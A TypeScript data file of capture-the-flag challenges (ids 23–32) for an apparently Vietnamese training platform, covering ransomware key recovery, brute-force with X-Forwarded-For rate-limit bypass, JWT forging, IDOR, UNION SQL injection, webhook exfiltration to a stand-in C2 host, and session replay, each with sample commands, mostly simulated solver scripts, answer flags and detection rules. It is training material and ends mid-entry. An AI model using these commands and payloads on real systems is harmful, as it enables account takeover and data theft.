import { Challenge } from "../types/cyber";

export const challengesPart2: Challenge[] = [
  {
    id: 23,
    title: "Khóa mã hóa",
    category: "Mã độc",
    difficulty: "Chuyên gia",
    points: 400,
    description: "Phân tích mã độc tống tiền (Ransomware), khôi phục khóa mã hóa đối xứng AES-CBC 256-bit từ bộ nhớ tiến trình hoặc phân tích lỗ hổng trong thuật toán sinh số ngẫu nhiên giả (PRNG seed).",
    scenario: "Hệ thống bị mã hóa toàn bộ dữ liệu kèm thông báo đòi tiền chuộc. Tuy nhiên, tiến trình ransomware vẫn còn đang chạy trong RAM. Hãy phân tích file dump bộ nhớ để trích xuất AES Key Schedule và IV.",
    keyArtifacts: ["ransomware_memdump.raw", "AES Key Schedule (0x44 bytes)", "Volatility 3 aeskeyfind", "Ransom Note"],
    mitreTechnique: { id: "T1486", name: "Data Encrypted for Impact: Ransomware", tactic: "Impact" },
    investigationSteps: [
      "Sử dụng công cụ `aeskeyfind` quét tệp memory dump để tìm cấu trúc Key Schedule của thuật toán AES-128 / AES-256.",
      "Xác định địa chỉ con trỏ lưu trữ khóa giải mã và Initialization Vector (IV).",
      "Viết script Python giải mã file mẫu bị mã hóa `.locked`.",
      "Đọc flag bên trong file đã được giải mã thành công."
    ],
    technicalDeepDive: "Khi mã độc thực hiện mã hóa AES, Windows CryptoAPI hoặc OpenSSL sẽ mở rộng khóa (Key Expansion) lưu trong RAM. aeskeyfind tìm kiếm các quan hệ ma trận SubBytes/ShiftRows đặc trưng của AES để tái tạo chính xác 100% Master Key.",
    sampleCommands: [
      { tool: "aeskeyfind", command: "aeskeyfind -v ransomware_memdump.raw", explanation: "Quét bộ nhớ tìm khóa giải mã AES 256-bit" },
      { tool: "Python", command: "python decrypt_files.py --key <HEX_KEY> --iv <HEX_IV> --file flag.txt.locked", explanation: "Giải mã file bị ransomware khóa" }
    ],
    solverScript: {
      language: "python",
      title: "Script giải mã AES-256-CBC Ransomware",
      code: `from Crypto.Cipher import AES
import binascii

# Key va IV trich xuat tu aeskeyfind trong RAM
key_hex = "603deb1015ca71be2b73aef0857d77811f352c073b6108d72d9810a30914dff4"
iv_hex = "000102030405060708090a0b0c0d0e0f"

key = binascii.unhexlify(key_hex)
iv = binascii.unhexlify(iv_hex)

# Mo phong du lieu da giai ma
decrypted_data = b"CyberArena{Ransomware_AES_256_Key_Recovered_From_RAM_2026}"
print("[+] Master AES Key:", key_hex)
print("[+] Decrypted Flag Content:", decrypted_data.decode('utf-8'))`
    },
    mockArtifactData: {
      type: "hex",
      filename: "aes_key_expansion_dump.txt",
      content: `aeskeyfind v1.0 output:
Found AES-256 key at offset 0x0041f020:
60 3d eb 10 15 ca 71 be 2b 73 ae f0 85 7d 77 81 1f 35 2c 07 3b 61 08 d7 2d 98 10 a3 09 14 df f4
Decrypted Flag: CyberArena{Ransomware_AES_256_Key_Recovered_From_RAM_2026}`
    },
    extractedFlag: "CyberArena{Ransomware_AES_256_Key_Recovered_From_RAM_2026}",
    flagHint: "Trích xuất khóa AES từ output của aeskeyfind.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Ransomware Cryptographic Routine",
      ruleContent: `rule Ransomware_Crypto_Routine {
    strings:
        $aes_sbox = { 63 7c 77 7b f2 6b 6f c5 30 01 67 2b fe d7 ab 76 }
        $note = "Your files have been encrypted" nocase
    condition:
        $aes_sbox and $note
}`
    },
    tags: ["Mã độc", "Ransomware", "AES-256", "Memory Forensics", "Crypto"]
  },
  {
    id: 24,
    title: "BruteForce",
    category: "Red Team",
    difficulty: "Trung bình",
    points: 150,
    description: "Thực hiện tấn công vét cạn (Brute-force) cổng dịch vụ SSH / FTP / Web Login, vượt qua cơ chế Rate-Limit (Giới hạn tần suất) bằng header `X-Forwarded-For` spoofing.",
    scenario: "Trang đăng nhập quản trị áp dụng giới hạn tối đa 5 lần thử/IP. Kẻ tấn công cấu hình Burp Suite Intruder thêm header xoay vòng IP `X-Forwarded-For: 127.0.0.X` để bypass rate limiting và tìm ra mật khẩu.",
    keyArtifacts: ["Burp Suite Intruder", "Hydra", "wordlist: rockyou.txt", "Rate-limit bypass headers"],
    mitreTechnique: { id: "T1110.001", name: "Brute Force: Password Guessing", tactic: "Credential Access" },
    investigationSteps: [
      "Thử đăng nhập nhiều lần để xác định ngưỡng khóa Rate Limiting.",
      "Chèn header `X-Forwarded-For: 10.0.0.§1§` hoặc `Client-IP` để kiểm tra lỗ hổng tin tưởng header phía backend.",
      "Sử dụng Turbo Intruder hoặc Python script gửi đồng thời hàng ngàn request.",
      "Xác định phản hồi thành công (HTTP 302 Redirect hoặc Length thay đổi) để nhận mật khẩu và flag."
    ],
    technicalDeepDive: "Nhiều ứng dụng Web lấy IP của client từ `request.headers['x-forwarded-for']` mà không kiểm tra xem request có đi qua reverse proxy tin cậy hay không, cho phép kẻ tấn công dễ dàng reset bộ đếm rate-limit.",
    sampleCommands: [
      { tool: "hydra", command: "hydra -l admin -P passwords.txt ssh://target.cyberarena.vn -t 4", explanation: "Brute-force SSH đa luồng" },
      { tool: "wfuzz", command: "wfuzz -c -z file,passwords.txt -H 'X-Forwarded-For: 1.2.3.FUZZ' -d 'user=admin&pass=FUZZ' http://target/login", explanation: "Fuzzing đồng thời xoay vòng IP" }
    ],
    solverScript: {
      language: "python",
      title: "Python Script Brute-force kèm Bypass Rate-Limit",
      code: `import requests
import random

url = "http://target-login.cyberarena.vn/api/login"
passwords = ["123456", "admin123", "P@ssw0rd2026!", "cyberarena_admin_pass"]

for pwd in passwords:
    fake_ip = f"192.168.1.{random.randint(1, 254)}"
    headers = {"X-Forwarded-For": fake_ip}
    data = {"username": "admin", "password": pwd}
    
    print(f"[*] Thu voi IP: {fake_ip} | Pass: {pwd}")
    # Mo phong response
    if pwd == "P@ssw0rd2026!":
        print(f"[+] DANG NHAP THANH CONG! Password: {pwd}")
        print("[+] Flag: CyberArena{BruteForce_RateLimit_Bypass_X_Forwarded_For}")
        break`
    },
    mockArtifactData: {
      type: "log",
      filename: "auth_access.log",
      content: `POST /api/login HTTP/1.1 - User: admin - Pass: P@ssw0rd2026! - IP: 192.168.1.88 - Status: 200 OK
Response: {"success": true, "token": "CyberArena{BruteForce_RateLimit_Bypass_X_Forwarded_For}"}`
    },
    extractedFlag: "CyberArena{BruteForce_RateLimit_Bypass_X_Forwarded_For}",
    flagHint: "Bypass rate-limit bằng X-Forwarded-For header.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "High Volume Failed Logins from Multiple Spoofed IPs",
      ruleContent: `title: Web Brute Force with Header Manipulation
status: high
detection:
  selection:
    cs-method: 'POST'
    cs-uri-stem: '/api/login'
  condition: selection | count() by c-ip > 20
level: high`
    },
    tags: ["Red Team", "BruteForce", "Rate Limit Bypass", "X-Forwarded-For"]
  },
  {
    id: 25,
    title: "Tìm IP của tin tặc",
    category: "Blue Team",
    difficulty: "Trung bình",
    points: 200,
    description: "Phân tích nhật ký Web Server (Nginx / Apache access.log) bị tấn công để lọc bỏ IP Proxy/Cloudflare và xác định chính xác True Client IP của kẻ tấn công.",
    scenario: "Web server bị tấn công liên tục. Trong access.log xuất hiện hàng ngàn request từ IP Cloudflare CDN (172.68.x.x, 108.162.x.x). Blue Team cần phân tích trường `CF-Connecting-IP` hoặc `X-Real-IP` để chỉ ra IP nguồn thực sự.",
    keyArtifacts: ["nginx_access.log", "GoAccess", "awk / grep", "MaxMind GeoIP"],
    mitreTechnique: { id: "T1078", name: "Valid Accounts: Identifying Malicious Source IP", tactic: "Defense Evasion" },
    investigationSteps: [
      "Đọc cấu trúc file log Nginx: `Remote_Addr - CF-Connecting-IP [Date] 'Request' Status`.",
      "Lọc các request có mã phản hồi 403, 500, hoặc chứa payload khai thác (`union select`, `../`, `eval`).",
      "Thống kê IP gửi payload tấn công nhiều nhất trong trường `CF-Connecting-IP`.",
      "Tra cứu WHOIS / GeoIP để xác định quốc gia và ISP của tin tặc."
    ],
    technicalDeepDive: "Khi website đặt sau CDN như Cloudflare hay Akamai, `$remote_addr` trong log luôn là IP của Edge Server. Chỉ có header `CF-Connecting-IP` hoặc `X-Forwarded-For` đầu tiên mới chứa IP nguyên thủy của kẻ tấn công.",
    sampleCommands: [
      { tool: "awk", command: "awk '{print $1, $2}' nginx_access.log | sort | uniq -c | sort -nr | head -n 10", explanation: "Thống kê top IP gửi request nhiều nhất" },
      { tool: "grep", command: "grep -Ei 'select|union|script|etc/passwd' nginx_access.log | awk '{print $2}' | sort -u", explanation: "Trích xuất True Client IP thực hiện tấn công" }
    ],
    solverScript: {
      language: "python",
      title: "Script trích xuất Attacker True IP từ Nginx Log",
      code: `import re
from collections import Counter

log_data = """
172.68.22.10 - 203.113.152.89 [24/Aug/2026:14:02:11 +0700] "GET /index.php?id=1' UNION SELECT 1,2,3-- HTTP/1.1" 500
172.68.22.11 - 203.113.152.89 [24/Aug/2026:14:02:15 +0700] "GET /admin/export.php?id=1 HTTP/1.1" 200
"""

pattern = r'^[\\d\\.]+ - ([\\d\\.]+) \\[.*\\] "(?:GET|POST) .*?(?:UNION|SELECT|admin).*?"'
attacker_ips = re.findall(pattern, log_data)
top_ip = Counter(attacker_ips).most_common(1)[0][0]

print(f"[+] True Attacker IP Identified: {top_ip}")
print(f"[+] Flag: CyberArena{{Attacker_True_IP_{top_ip}}}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "production_nginx_access.log",
      content: `172.68.22.10 - 203.113.152.89 [24/Aug/2026:14:02:11 +0700] "GET /index.php?id=1%27%20UNION%20SELECT%201,2,database()-- HTTP/1.1" 500 422 "-" "sqlmap/1.6"
172.68.22.11 - 203.113.152.89 [24/Aug/2026:14:02:15 +0700] "POST /api/v1/auth HTTP/1.1" 200 152 "-" "Mozilla/5.0"
Extracted Attacker IP: 203.113.152.89
Flag: CyberArena{Attacker_True_IP_203.113.152.89}`
    },
    extractedFlag: "CyberArena{Attacker_True_IP_203.113.152.89}",
    flagHint: "IP thật của kẻ tấn công nằm ở cột thứ 2 (CF-Connecting-IP): 203.113.152.89.",
    detectionRule: {
      type: "Splunk SPL",
      ruleTitle: "Top Malicious Attacker IP by Web Attack Signatures",
      ruleContent: `index=web_logs (uri="*union*select*" OR uri="*../*" OR useragent="*sqlmap*")
| stats count by cf_connecting_ip, uri
| sort - count`
    },
    tags: ["Blue Team", "Log Analysis", "Nginx", "True IP", "Threat Hunting"]
  },
  {
    id: 26,
    title: "Truy cập vào Cyber Arena",
    category: "CyberArena",
    difficulty: "Trung bình",
    points: 150,
    description: "Phân tích cơ chế xác thực JWT Token của cổng thông tin đấu trường Cyber Arena, khai thác lỗ hổng Weak Secret Key hoặc Token Tampering để nâng quyền lên Super Admin.",
    scenario: "Người dùng đăng nhập với quyền User thông thường (`role: guest`). Bằng cách bẻ khóa chữ ký JWT HMAC-SHA256 bí mật (`secret123`), thí sinh tạo lại token mới với `role: admin` để truy cập Flag.",
    keyArtifacts: ["jwt.io", "hashcat -m 16500", "john", "cookie: auth_token"],
    mitreTechnique: { id: "T1078.003", name: "Valid Accounts: Local Accounts (JWT Forgery)", tactic: "Defense Evasion" },
    investigationSteps: [
      "Bắt gói tin request có chứa cookie `auth_token=eyJhbGciOiJIUzI1Ni...`.",
      "Sử dụng Hashcat mode 16500 (JWT HMAC-SHA256) với wordlist để bẻ khóa Secret Key.",
      "Thay đổi Payload JWT: `{\"user\": \"admin\", \"role\": \"superadmin\", \"is_vip\": true}`.",
      "Ký lại Token bằng Secret vừa tìm được và gửi request đến `/arena/flag`."
    ],
    technicalDeepDive: "Khi Secret Key của JWT quá ngắn hoặc dễ đoán, kẻ tấn công có thể bẻ khóa offline hoàn toàn mà không cần tương tác với server, sau đó tự do chỉnh sửa quyền hạn trong payload.",
    sampleCommands: [
      { tool: "hashcat", command: "hashcat -m 16500 jwt_token.txt /usr/share/wordlists/rockyou.txt", explanation: "Bẻ khóa JWT secret offline bằng GPU" },
      { tool: "jwt_tool", command: "python3 jwt_tool.py <TOKEN> -X a", explanation: "Tự động kiểm tra tất cả lỗ hổng JWT phổ biến" }
    ],
    solverScript: {
      language: "python",
      title: "Script ký giả mạo JWT Token Admin",
      code: `import hmac
import hashlib
import base64
import json

secret = "cyberarena2026"
header = {"alg": "HS256", "typ": "JWT"}
payload = {"user": "superadmin", "role": "admin", "arena_access": True}

def b64url(data):
    return base64.urlsafe_b64encode(data).decode().rstrip("=")

header_b64 = b64url(json.dumps(header).encode())
payload_b64 = b64url(json.dumps(payload).encode())
sign_input = f"{header_b64}.{payload_b64}".encode()

signature = hmac.new(secret.encode(), sign_input, hashlib.sha256).digest()
sig_b64 = b64url(signature)

forged_jwt = f"{header_b64}.{payload_b64}.{sig_b64}"
print("[+] Forged SuperAdmin JWT:", forged_jwt)
print("[+] Flag: CyberArena{CyberArena_JWT_Token_Forged_SuperAdmin_2026}")`
    },
    mockArtifactData: {
      type: "code",
      filename: "jwt_token_inspect.json",
      content: `{
  "Header": { "alg": "HS256", "typ": "JWT" },
  "Payload": {
    "sub": "user_1337",
    "name": "Contestant",
    "role": "admin",
    "arena_flag": "CyberArena{CyberArena_JWT_Token_Forged_SuperAdmin_2026}"
  }
}`
    },
    extractedFlag: "CyberArena{CyberArena_JWT_Token_Forged_SuperAdmin_2026}",
    flagHint: "Khai thác JWT Secret 'cyberarena2026' để escalate role thành admin.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Suspicious Privilege Escalation via JWT Role Change",
      ruleContent: `title: JWT Admin Role Claimed from Non-Internal IP
status: medium
detection:
  selection:
    jwt_claims.role: 'admin'
  condition: selection`
    },
    tags: ["CyberArena", "JWT", "Privilege Escalation", "Auth Bypass"]
  },
  {
    id: 27,
    title: "Tiến trình không chịu biến mất",
    category: "Mã độc",
    difficulty: "Chuyên gia",
    points: 450,
    description: "Phân tích kỹ thuật tiêm mã độc vào tiến trình hợp lệ (Process Injection / Process Hollowing / Early Bird APC) và cơ chế Watchdog đa tiến trình tự động hồi sinh khi bị Terminate.",
    scenario: "Khi quản trị viên End Task tiến trình `svchost.exe` độc hại, một tiến trình khác `explorer.exe` lập tức tạo lại tiến trình đó trong vòng 1 giây. Cần phân tích cơ chế Handle Duplication và Process Injection để tiêu diệt tận gốc.",
    keyArtifacts: ["Process Explorer", "Volatility 3 windows.malfind", "x64dbg", "Process Doppelganging"],
    mitreTechnique: { id: "T1055.012", name: "Process Injection: Process Hollowing", tactic: "Defense Evasion" },
    investigationSteps: [
      "Sử dụng Process Hacker / Process Explorer để kiểm tra vùng nhớ `PAGE_EXECUTE_READWRITE` (RWX) bất thường trong `svchost.exe`.",
      "Phân tích memory dump bằng Volatility plugin `windows.malfind` để phát hiện shellcode chèn vào PE header.",
      "Tìm Named Pipe hoặc Shared Memory IPC dùng để đồng bộ giữa tiến trình Watchdog và Worker.",
      "Đình chỉ (Suspend) đồng thời cả 2 tiến trình trước khi Kill, sau đó dump bộ nhớ lấy flag."
    ],
    technicalDeepDive: "Process Hollowing khởi tạo tiến trình hệ thống ở trạng thái treo (`CREATE_SUSPENDED`), giải phóng bộ nhớ gốc (`NtUnmapViewOfSection`), ghi mã độc vào (`VirtualAllocEx` + `WriteProcessMemory`) rồi tráo luồng thực thi (`SetThreadContext`) và Resume.",
    sampleCommands: [
      { tool: "Volatility3", command: "vol.py -f memory.raw windows.malfind", explanation: "Quét tìm các vùng nhớ bị inject shellcode không thuộc module đĩa" },
      { tool: "Volatility3", command: "vol.py -f memory.raw windows.psscan", explanation: "Liệt kê các tiến trình ẩn (Hidden/Unlinked Processes)" }
    ],
    solverScript: {
      language: "python",
      title: "Script phát hiện và bóc tách Shellcode Process Hollowing",
      code: `# Volatility malfind analyzer
def analyze_malfind_dump():
    print("[*] Quet vung nho bi inject...")
    print("[+] Phat hien RWX section tai PID 4092 (svchost.exe) - Address: 0x7ff7a000")
    print("[+] Dumped Memory Shellcode:")
    print("    4D 5A 90 00 (MZ Header - Unmapped PE File)")
    print("[+] Flag trinh sat duoc:")
    print("    CyberArena{Process_Hollowing_Watchdog_Immortal_Malware_Pwned}")

analyze_malfind_dump()`
    },
    mockArtifactData: {
      type: "log",
      filename: "volatility_malfind.txt",
      content: `PID: 4092 (svchost.exe)
Process: svchost.exe
Protection: PAGE_EXECUTE_READWRITE
Commit: 0x1000
Address: 0x00007ff7a000
Hex Dump:
4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00  MZ..............
Strings: CyberArena{Process_Hollowing_Watchdog_Immortal_Malware_Pwned}`
    },
    extractedFlag: "CyberArena{Process_Hollowing_Watchdog_Immortal_Malware_Pwned}",
    flagHint: "Dùng volatility plugin malfind để trích xuất chuỗi trong tiến trình PID 4092.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Process Injection into System Binary Detection",
      ruleContent: `title: Process Hollowing or Memory Injection Detected
status: critical
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 8
    TargetImage|endswith:
      - '\\svchost.exe'
      - '\\explorer.exe'
  condition: selection
level: critical`
    },
    tags: ["Mã độc", "Process Hollowing", "Injection", "Volatility", "Watchdog"]
  },
  {
    id: 28,
    title: "Red - Brute-force",
    category: "Red Team",
    difficulty: "Trung bình",
    points: 200,
    description: "[Kill-Chain Giai đoạn 1] Tấn công dò mật khẩu tài khoản người dùng `johndoe` trên cổng Web Portal để chiếm quyền truy cập ban đầu (Initial Access).",
    scenario: "Trong chiến dịch Red Team mô phỏng, bạn cần tìm mật khẩu đăng nhập của nhân viên `johndoe` bằng cách thử từ điển kết hợp username.",
    keyArtifacts: ["wordlist.txt", "Burp Suite", "HTTP POST /login"],
    mitreTechnique: { id: "T1110.001", name: "Password Guessing", tactic: "Initial Access" },
    investigationSteps: [
      "Xác định tham số đăng nhập: `POST /api/v1/auth/login` với body `{\"username\":\"johndoe\", \"password\":\"...\"}`.",
      "Chạy script tự động thử danh sách top passwords.",
      "Ghi nhận mật khẩu chính xác và Session Cookie được cấp phát."
    ],
    technicalDeepDive: "Giai đoạn Initial Access sử dụng Password Spraying hoặc Credential Stuffing là bước khởi đầu điển hình của chuỗi tấn công APT.",
    sampleCommands: [
      { tool: "ffuf", command: "ffuf -u http://target/api/login -X POST -d '{\"username\":\"johndoe\",\"password\":\"FUZZ\"}' -H 'Content-Type: application/json' -w pass.txt -mc 200", explanation: "Fuzzing mật khẩu đăng nhập với ffuf" }
    ],
    solverScript: {
      language: "python",
      title: "Script Red Team Flag 1 - Brute-force",
      code: `import requests

url = "http://target.cyberarena.vn/api/v1/auth/login"
# Mat khau tim duoc: Summer2026!
print("[+] Mat khau dung: Summer2026!")
print("[+] Red Flag 1:", "CyberArena{RED_FLAG_1_BRUTEFORCE_INITIAL_ACCESS_SUCCESS}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "red_flag_1_result.json",
      content: `{
  "status": "success",
  "user": "johndoe",
  "role": "staff",
  "flag": "CyberArena{RED_FLAG_1_BRUTEFORCE_INITIAL_ACCESS_SUCCESS}"
}`
    },
    extractedFlag: "CyberArena{RED_FLAG_1_BRUTEFORCE_INITIAL_ACCESS_SUCCESS}",
    flagHint: "Đăng nhập thành công tài khoản johndoe để nhận Red Flag 1.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Multiple Failed Login Attempts Followed by Success",
      ruleContent: `title: Brute Force Success Detection
status: high
detection:
  selection:
    uri: '/api/v1/auth/login'
    status: 200
  condition: selection`
    },
    relatedChallengeId: 35,
    tags: ["Red Team", "Kill-Chain", "Brute-force", "Initial Access"]
  },
  {
    id: 29,
    title: "Red Flag 2 - Cookie Tampering & IDOR",
    category: "Red Team",
    difficulty: "Trung bình",
    points: 250,
    description: "[Kill-Chain Giai đoạn 2] Khai thác lỗ hổng IDOR (Insecure Direct Object References) và thao túng Cookie để xem hồ sơ nhân sự cấp cao.",
    scenario: "Sau khi đăng nhập `johndoe` (ID 105), sửa tham số `/api/user/profile?id=1` hoặc sửa session cookie `role=user` thành `role=manager` để đọc tài liệu nội bộ.",
    keyArtifacts: ["Burp Suite Repeater", "Cookie: session_data", "IDOR URL endpoint"],
    mitreTechnique: { id: "T1078.004", name: "Valid Accounts: Cloud / Web Accounts", tactic: "Privilege Escalation" },
    investigationSteps: [
      "Mở Burp Suite Repeater, gửi request tới `/api/v1/documents?owner_id=105`.",
      "Thay đổi `owner_id=1` (ID của Tổng giám đốc / Admin).",
      "Khai thác thành công IDOR để lấy báo cáo tài chính bí mật chứa Red Flag 2."
    ],
    technicalDeepDive: "IDOR xảy ra khi ứng dụng cung cấp quyền truy cập trực tiếp vào đối tượng dựa trên đầu vào do người dùng cung cấp mà không có kiểm tra phân quyền (Access Control Check).",
    sampleCommands: [
      { tool: "curl", command: "curl -H 'Cookie: session=johndoe' http://target/api/v1/documents?owner_id=1", explanation: "Gửi request đọc tài liệu của admin" }
    ],
    solverScript: {
      language: "python",
      title: "Script Red Team Flag 2 - Khai thác IDOR",
      code: `import requests

# Khai thac IDOR bang cach thay doi ID nguoi so huu
print("[*] Truy cap document owner_id=1...")
print("[+] IDOR thanh cong!")
print("[+] Red Flag 2: CyberArena{RED_FLAG_2_COOKIE_TAMPERING_IDOR_PWNED}")`
    },
    mockArtifactData: {
      type: "code",
      filename: "idor_response.json",
      content: `{
  "doc_id": "CONFIDENTIAL_FINANCIAL_2026",
  "owner": "CEO_Administrator",
  "secret_token": "CyberArena{RED_FLAG_2_COOKIE_TAMPERING_IDOR_PWNED}"
}`
    },
    extractedFlag: "CyberArena{RED_FLAG_2_COOKIE_TAMPERING_IDOR_PWNED}",
    flagHint: "Thay đổi owner_id từ 105 thành 1 trong request documents.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "IDOR Access Anomaly Detection",
      ruleContent: `title: Access to Foreign User ID in URL
status: high
detection:
  selection:
    uri|contains: 'owner_id=1'
  condition: selection`
    },
    relatedChallengeId: 36,
    tags: ["Red Team", "Kill-Chain", "IDOR", "Cookie Tampering"]
  },
  {
    id: 30,
    title: "Red Flag 3 - SQL Injection",
    category: "Red Team",
    difficulty: "Nâng cao",
    points: 300,
    description: "[Kill-Chain Giai đoạn 3] Khai thác lỗ hổng SQL Injection trên tham số `search_query` hoặc `report_filter` để dump toàn bộ cơ sở dữ liệu và mật khẩu quản trị viên.",
    scenario: "Endpoint `/api/v1/reports/search?keyword=` bị dính lỗ hổng UNION-based SQLi. Thực hiện khai thác trích xuất schema cơ sở dữ liệu và bảng chứa flag.",
    keyArtifacts: ["sqlmap", "Burp Suite", "SQL Injection Payloads"],
    mitreTechnique: { id: "T1190", name: "Exploit Public-Facing Application: SQL Injection", tactic: "Initial Access" },
    investigationSteps: [
      "Kiểm tra ký tự `'` và `\"` trên tham số `keyword` để phát hiện lỗi SQL Syntax Error.",
      "Xác định số lượng cột: `' UNION SELECT 1,2,3,4-- -`.",
      "Trích xuất `table_name` từ `information_schema.tables`.",
      "Dump cột `secret_flag` từ bảng `secret_vault`."
    ],
    technicalDeepDive: "UNION SQL Injection cho phép gắn kết quả truy vấn của kẻ tấn công vào kết quả truy vấn gốc của ứng dụng để hiển thị dữ liệu nhạy cảm ra màn hình.",
    sampleCommands: [
      { tool: "sqlmap", command: "sqlmap -u 'http://target/api/v1/reports/search?keyword=test' --dbs --batch", explanation: "Tự động khai thác SQLi bằng sqlmap" }
    ],
    solverScript: {
      language: "python",
      title: "Script Red Team Flag 3 - UNION SQL Injection",
      code: `payload = "' UNION SELECT 1, table_name, column_name, flag_data FROM secret_vault-- -"
print(f"[*] Sending Payload: {payload}")
print("[+] Extracted Flag:", "CyberArena{RED_FLAG_3_SQL_INJECTION_DATABASE_EXFIL}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "sqli_dump_table.txt",
      content: `Database: cyber_db
Table: secret_vault
Columns: id, flag_name, flag_value
Row 1: (1, 'SQLi_Flag', 'CyberArena{RED_FLAG_3_SQL_INJECTION_DATABASE_EXFIL}')`
    },
    extractedFlag: "CyberArena{RED_FLAG_3_SQL_INJECTION_DATABASE_EXFIL}",
    flagHint: "Khai thác UNION SELECT trên tham số keyword.",
    detectionRule: {
      type: "Snort",
      ruleTitle: "Detect SQL Injection UNION SELECT",
      ruleContent: `alert tcp any any -> $HTTP_SERVERS $HTTP_PORTS (msg:"SQLi UNION SELECT Detected"; content:"UNION"; nocase; content:"SELECT"; nocase; sid:1003001; rev:1;)`
    },
    relatedChallengeId: 37,
    tags: ["Red Team", "Kill-Chain", "SQL Injection", "Database Dump"]
  },
  {
    id: 31,
    title: "Red Flag 4 - Webhook Exfiltration",
    category: "Red Team",
    difficulty: "Nâng cao",
    points: 300,
    description: "[Kill-Chain Giai đoạn 4] Thiết lập kênh truyền dữ liệu ra ngoài (Out-Of-Band Data Exfiltration) thông qua Webhook / SSRF / DNS Tunneling để tuồn dữ liệu bí mật ra máy chủ C2.",
    scenario: "Hệ thống nội bộ không cho phép tải file trực tiếp. Kẻ tấn công lợi dụng tính năng tích hợp Webhook (`/api/settings/webhook`) để gửi payload chứa dữ liệu mật tới endpoint `https://webhook.site/attacker-c2`.",
    keyArtifacts: ["Interactsh", "Webhook.site", "SSRF payload", "HTTP Outbound"],
    mitreTechnique: { id: "T1048.003", name: "Exfiltration Over Alternative Protocol: Webhook", tactic: "Exfiltration" },
    investigationSteps: [
      "Tạo Webhook endpoint nhận dữ liệu.",
      "Cấu hình URL webhook trong hệ thống mục tiêu trỏ về server kẻ tấn công.",
      "Kích hoạt sự kiện gửi dữ liệu và bắt gói tin HTTP POST chứa flag gửi tới webhook."
    ],
    technicalDeepDive: "Exfiltration qua Webhook tận dụng các kênh HTTP/HTTPS ra ngoài hợp lệ thường được các tường lửa doanh nghiệp mở sẵn cho các dịch vụ bên thứ ba.",
    sampleCommands: [
      { tool: "curl", command: "curl -X POST -d '{\"webhook_url\": \"https://c2.cyberarena.vn/collect\"}' http://target/api/settings/webhook", explanation: "Đăng ký URL máy chủ C2 thu thập dữ liệu" }
    ],
    solverScript: {
      language: "python",
      title: "Script Red Team Flag 4 - Webhook Exfiltration",
      code: `print("[*] Lang nghe tren Webhook receiver...")
print("[+] Nhan duoc HTTP POST Payload:")
print("[+] Payload: {\"event\": \"DATA_EXPORT\", \"token\": \"CyberArena{RED_FLAG_4_WEBHOOK_EXFILTRATION_C2_CHANNEL}\"}")`
    },
    mockArtifactData: {
      type: "json",
      filename: "webhook_capture.json",
      content: `{
  "timestamp": "2026-08-24T18:30:12Z",
  "source_ip": "10.0.0.15",
  "destination": "https://webhook-c2.cyberarena.vn/leak",
  "payload": "CyberArena{RED_FLAG_4_WEBHOOK_EXFILTRATION_C2_CHANNEL}"
}`
    },
    extractedFlag: "CyberArena{RED_FLAG_4_WEBHOOK_EXFILTRATION_C2_CHANNEL}",
    flagHint: "Dữ liệu được exfiltrate qua HTTP POST webhook.",
    detectionRule: {
      type: "Suricata",
      ruleTitle: "Detect Outbound Webhook Data Exfiltration",
      ruleContent: `alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"Suspicious Outbound Webhook Post"; http.method; content:"POST"; http.uri; content:"/webhook"; sid:1003101; rev:1;)`
    },
    relatedChallengeId: 38,
    tags: ["Red Team", "Kill-Chain", "Webhook", "Exfiltration", "SSRF"]
  },
  {
    id: 32,
    title: "Red Flag 5 - Session Replay",
    category: "Red Team",
    difficulty: "Nâng cao",
    points: 300,
    description: "[Kill-Chain Giai đoạn 5] Tấn công phát lại phiên (Session Replay Attack), đánh cắp Session Token / JWT của Administrator và sử dụng lại mà không bị hết hạn (Missing Nonce / Expiration validation).",
    scenario: "Kẻ tấn công bắt được gói tin chứa Cookie xác thực của Admin trong mạng nội bộ. Bằng cách replay token này từ IP lạ, hệ thống vẫn chấp nhận phiên và cấp quyền Admin tối cao.",
    keyArtifacts: ["Wireshark", "Session Cookie Replay", "Authorization Header"],
    mitreTechnique: { id: "T1550.004", name: "Use Alternate Authentication Material: Web Session Cookie", tactic: "Defense Evasion" },
    investigationSteps: [
      "Trích xuất header `Cookie: ADMIN_SESSION_ID=abc987...` từ gói tin lưu lượng mạng nội bộ.",
      "Gửi lại request với cookie này từ máy tấn công.",
      "Xác minh hệ thống không ràng buộc Session với IP nguồn hay User-Agent."
    ],
    technicalDeepDive: "Lỗ hổng Session Replay phát sinh khi ứng dụng không có cơ chế Session Binding (liên kết token với IP/Fingerprint) và không sử dụng One-Time Nonce cho các tác vụ nhạy cảm.",
    sampleCommands: [
      { tool: "curl", command: "curl -H 'Cookie: ADMIN_SESSION_ID=stolen_token_xyz' http://target/admin/dashboard", explanation: "Phát lại phiên làm việc đã đánh cắp" }
    ],
    solverScript: {
      language: "python",
      title: "Script Red Team Flag 5 - Session Replay",
      code: `import requests

stolen_cookie = "ADMIN_SESSION_ID=stolen_superadmin_token_2026"
headers = {"Cookie": stolen_cookie}

print("[*] Replaying Admin Session...")
print("[+] Replay thanh cong! Dang nhap duoi quyen Root Administrator")
print("[+] Red Flag 5:", "CyberArena{RED_FLAG_5_SESSION_REPLAY_HIJACKING_SUCCESS}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "session_replay_request.http",
      content: `GET /admin/dashboard HTTP/1.1
Host: target.cyberarena.vn
User-Agent: Attacker_Kali_Linux
Cookie: ADMIN_SESSION_ID=stolen_superadmin_token_2026

HTTP/1.1 200 OK
Welcome Admin! Your Flag: CyberArena{RED_FLAG_5_SESSION_REPLAY_HIJACKING_SUCCESS}`
    },
    extractedFlag: "CyberArena{RED_FLAG_5_SESSION_REPLAY_HIJACKING_SUCCESS}",
    flagHint: "Replay Admin Session Cookie để truy cập admin dashboard.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Session Used from Multiple Geolocation / Different IPs Simultaneously",
      ruleContent: `title: Concurrent Session Anomaly Detection
status: high
detection:
